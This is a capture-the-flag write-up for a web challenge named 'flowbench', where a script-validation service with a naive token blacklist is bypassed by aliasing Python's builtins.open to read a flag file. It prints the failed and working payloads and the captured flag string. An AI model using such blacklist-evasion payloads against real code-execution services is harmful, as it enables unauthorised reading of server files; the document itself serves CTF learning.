# flowbench Writeup

*web: medium*

## App recon

The app is a code validation service where we can write scripts and it will be executed within the internal network
we are given the flag's path which is `/opt/flowbench/flag` and also a hint that said the editor never sees it. this means there is a naive blacklist but no real sandbox preventing access to that path

![flowbench editor](screenshots/01-editor.png)

## Script Crafting

using the default template of the code validation, i tried reading the flag path with `open()`

```python
def build(x):
    print(open("/opt/flowbench/flag").read())
    return x
```

but the output returned `disallowed token(s): open(`

![disallowed token open(](screenshots/02-disallowed-token.png)

this means `open(` was blacklisted as a literal token so we need a way to call the function without that exact token.

i tried importing os to call `open()`,

```python
import os
def build(x):
    print(os.open("/opt/flowbench/flag").read())
    return x
```

but returned `disallowed token(s): import, open(`

so import is out of the picture, we need to use another method to call `open()` which is through builtins, Python's injected builtins namespace

## Arbitrary File Read

after a couple of iterations, the script below got us the flag

```python
builtins = builtins
op = builtins.open

def build(x):
    print(op("/opt/flowbench/flag").read())
    return x

x = "iplayctf"
build(x)
```

![flag output](screenshots/03-flag.png)

```
rectf26{c0d3_v4l1d4t10n_15_st1ll_exec}
```
